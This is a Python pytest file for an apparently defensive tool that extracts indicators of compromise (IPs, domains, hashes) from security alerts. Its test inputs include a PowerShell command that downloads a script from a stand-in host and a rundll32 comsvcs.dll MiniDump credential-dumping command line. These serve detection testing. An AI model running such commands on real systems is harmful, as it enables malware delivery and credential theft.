import time
from datetime import UTC, datetime, timedelta
from typing import Any

import pytest

from cybersentinel.ingestion import Alert, normalise_alert
from cybersentinel.ioc import (
    IndicatorType,
    IPScope,
    extract_from_alert,
    extract_from_alerts,
)

NOW = datetime(2026, 11, 30, 12, 0, tzinfo=UTC)


def make_alert(**fields: Any) -> Alert:
    record: dict[str, Any] = {
        "timestamp": "2026-11-30T09:00:00Z",
        "source": "test",
        "severity": "low",
        "title": "Test alert",
    }
    record.update(fields)
    return normalise_alert(record, now=NOW)


def found(alert: Alert) -> dict[str, IndicatorType]:
    observations, _ = extract_from_alert(alert)
    return {o.indicator.value: o.indicator.type for o in observations}


def rejected(alert: Alert) -> dict[str, str]:
    _, rejections = extract_from_alert(alert)
    return {r.candidate: r.reason for r in rejections}


# --- structured fields -----------------------------------------------------


def test_structured_fields_are_extracted() -> None:
    alert = make_alert(
        source_ip="10.0.0.5",
        destination_ip="198.51.100.23",
        domain="Update.Example-CDN.test",
        file_hash="44D88612FEA8A8F36DE82E1278ABB02F",
    )
    assert found(alert) == {
        "10.0.0.5": IndicatorType.IPV4,
        "198.51.100.23": IndicatorType.IPV4,
        "update.example-cdn.test": IndicatorType.DOMAIN,
        "44d88612fea8a8f36de82e1278abb02f": IndicatorType.MD5,
    }


def test_private_ip_is_kept_with_scope() -> None:
    observations, _ = extract_from_alert(make_alert(source_ip="10.0.0.5"))
    assert observations[0].indicator.ip_scope is IPScope.PRIVATE


def test_sysmon_hashes_field_yields_each_hash() -> None:
    sha256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
    alert = make_alert(file_hash=f"MD5=44D88612FEA8A8F36DE82E1278ABB02F,SHA256={sha256}")
    assert found(alert) == {
        "44d88612fea8a8f36de82e1278abb02f": IndicatorType.MD5,
        sha256: IndicatorType.SHA256,
    }


def test_structured_domain_field_trusts_extension_like_tld() -> None:
    assert found(make_alert(domain="update.zip")) == {"update.zip": IndicatorType.DOMAIN}


def test_defanged_structured_domain() -> None:
    observations, _ = extract_from_alert(make_alert(domain="evil[.]example"))
    assert observations[0].indicator.value == "evil.example"
    assert observations[0].defanged


def test_ipv6_is_reported_as_unsupported() -> None:
    alert = make_alert(destination_ip="2001:db8::1")
    assert found(alert) == {}
    assert "not supported" in rejected(alert)["2001:db8::1"]


def test_invalid_structured_hash_is_rejected() -> None:
    assert "no MD5" in rejected(make_alert(file_hash="not-a-hash"))["not-a-hash"]


# --- free text -------------------------------------------------------------


def test_indicators_found_in_command_line() -> None:
    alert = make_alert(
        command_line=(
            'powershell.exe -nop -c "iwr http://files.example-cdn.test:8080/a.ps1 '
            '-OutFile C:\\Temp\\a.ps1"; ping 203.0.113.9'
        )
    )
    assert found(alert) == {
        "files.example-cdn.test": IndicatorType.DOMAIN,
        "203.0.113.9": IndicatorType.IPV4,
    }
    reasons = rejected(alert)
    assert "file extension" in reasons["powershell.exe"]
    assert "file extension" in reasons["a.ps1"]


def test_defanged_text_is_refanged_and_flagged() -> None:
    alert = make_alert(
        description="Beacon to hxxps://c2[.]evil-example[.]test from 198[.]51[.]100[.]7"
    )
    observations, _ = extract_from_alert(alert)
    by_value = {o.indicator.value: o for o in observations}
    assert set(by_value) == {"c2.evil-example.test", "198.51.100.7"}
    assert all(o.defanged for o in observations)


def test_plain_indicator_not_flagged_defanged_when_other_text_is() -> None:
    alert = make_alert(description="evil[.]example and good.example")
    by_value = {o.indicator.value: o.defanged for o in extract_from_alert(alert)[0]}
    assert by_value == {"evil.example": True, "good.example": False}


def test_email_address_yields_its_domain() -> None:
    assert found(make_alert(description="Phish from billing@pay-portal.example")) == {
        "pay-portal.example": IndicatorType.DOMAIN
    }


def test_sentence_punctuation_does_not_break_extraction() -> None:
    alert = make_alert(description="Connected to 203.0.113.9. Then resolved evil.example.")
    assert set(found(alert)) == {"203.0.113.9", "evil.example"}


@pytest.mark.parametrize(
    "text",
    [
        "Windows version 10.0.19041.1",  # 4+ dotted numbers: version, not IP
        "Build 1.2.3.4.5 released",
        "Ran C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "Opened report.pdf and notes.txt",
        "Value 3.14 and ratio 1.5",
        "Plain sentence with no indicators at all",
        "e.g. this, i.e. that",
    ],
)
def test_ordinary_text_is_not_an_indicator(text: str) -> None:
    assert found(make_alert(description=text)) == {}


def test_base64_does_not_produce_false_hashes() -> None:
    encoded = (
        "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAnAEMAeQBiAGUAcgBTAGUAbgB0AGkAbgBl"
        "AGwAIABzAHkAbgB0AGgAZQB0AGkAYwAgAHQAZQBzAHQAJwA="
    )
    assert found(make_alert(command_line=f"powershell -enc {encoded}")) == {}


def test_hex_run_of_wrong_length_is_rejected_with_reason() -> None:
    value = "a1" * 24  # 48 hex characters
    assert "length" in rejected(make_alert(description=f"id {value}"))[value]


def test_sha512_is_not_split_into_shorter_hashes() -> None:
    sha512 = "cf83e1357eefb8bdf1542850d66d8007d620e4050b5715dc83f4a921d36ce9ce" * 2
    assert found(make_alert(description=f"sha512 {sha512}")) == {}


def test_out_of_range_and_leading_zero_ips_rejected() -> None:
    alert = make_alert(description="bad 999.1.1.1 and 010.1.1.1")
    assert found(alert) == {}
    assert set(rejected(alert)) == {"999.1.1.1", "010.1.1.1"}


# --- deduplication and association ----------------------------------------


def test_same_indicator_in_several_fields_is_one_observation() -> None:
    alert = make_alert(
        destination_ip="203.0.113.9",
        title="Connection to 203.0.113.9",
        description="Host contacted 203[.]0[.]113[.]9 twice: 203.0.113.9",
    )
    observations, _ = extract_from_alert(alert)
    assert len(observations) == 1
    obs = observations[0]
    assert obs.alert_id == alert.alert_id
    assert obs.fields == ("destination_ip", "title", "description")
    assert obs.defanged


def test_case_variants_of_domain_and_hash_deduplicate() -> None:
    alert = make_alert(
        description="EVIL.example evil.EXAMPLE 44D88612FEA8A8F36DE82E1278ABB02F",
        file_hash="44d88612fea8a8f36de82e1278abb02f",
    )
    assert len(extract_from_alert(alert)[0]) == 2


def test_summary_aggregates_across_alerts() -> None:
    early = make_alert(timestamp="2026-11-30T08:00:00Z", destination_ip="203.0.113.9")
    late = make_alert(
        timestamp="2026-11-30T10:30:00Z",
        description="seen 203.0.113.9 again",
        domain="evil.example",
    )
    result = extract_from_alerts([late, early])

    assert len(result.observations) == 3
    top = result.indicators[0]
    assert top.indicator.value == "203.0.113.9"
    assert set(top.alert_ids) == {early.alert_id, late.alert_id}
    assert top.first_observed == early.timestamp
    assert top.last_observed == late.timestamp
    assert top.fields == ["description", "destination_ip"]
    assert result.indicators[1].indicator.value == "evil.example"
    assert result.indicators[1].alert_ids == [late.alert_id]


def test_alert_without_indicators() -> None:
    result = extract_from_alerts([make_alert()])
    assert result.indicators == []
    assert result.rejected == []


# --- robustness ------------------------------------------------------------


@pytest.mark.parametrize(
    "text",
    [
        "a." * 16_000,
        "a-" * 16_000 + ".",
        "1." * 16_000,
        "a" * 32_000,
        "f" * 32_000,
        ("x" * 62 + ".") * 500,
    ],
)
def test_pathological_input_is_fast(text: str) -> None:
    alert = make_alert(command_line=text[:32_768])
    start = time.perf_counter()
    extract_from_alert(alert)
    assert time.perf_counter() - start < timedelta(seconds=2).total_seconds()


def test_dump_file_names_are_not_domains() -> None:
    """Regression: the evaluation found "l.bin" extracted as a domain, which
    then linked unrelated credential-dumping incidents as 'confirmed'."""
    alert = make_alert(
        command_line=r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 "
        r"C:\Temp\l.bin full"
    )
    assert found(alert) == {}
    assert "file extension" in rejected(alert)["l.bin"]
